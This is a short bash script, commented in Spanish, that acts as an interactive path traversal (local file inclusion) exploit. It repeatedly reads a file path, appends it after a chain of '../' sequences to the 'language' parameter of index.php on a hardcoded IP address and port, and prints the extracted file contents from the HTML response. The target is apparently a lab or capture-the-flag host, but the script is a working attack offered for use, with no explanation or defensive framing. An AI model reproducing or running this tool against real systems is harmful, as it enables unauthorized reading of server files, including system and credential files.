#!/bin/bash

function ctrl_c() {
  echo -e "\n\n[!] Saliendo...\n"
  exit 1
}

trap ctrl_c SIGINT

#Variables globales

METHODS="http"
HOST="154.57.164.76"
PORT="32334"
PATH="index.php"
PAREMETER="language"
DEPTH="/../../../../../../../../"




while true; do

  echo -e "\n"

  read -p "file >> " command

  echo -e "\n"

  /usr/bin/curl -s -X GET  "$METHODS://$HOST:$PORT/$PATH?$PAREMETER=$DEPTH$command" | /usr/bin/awk '/<h2>/ {capture=1} /<p class="read-more">/ {print; capture=0} capture' | /usr/bin/head -n -5| /usr/bin/grep -v '<h2>Containers</h2>'

done
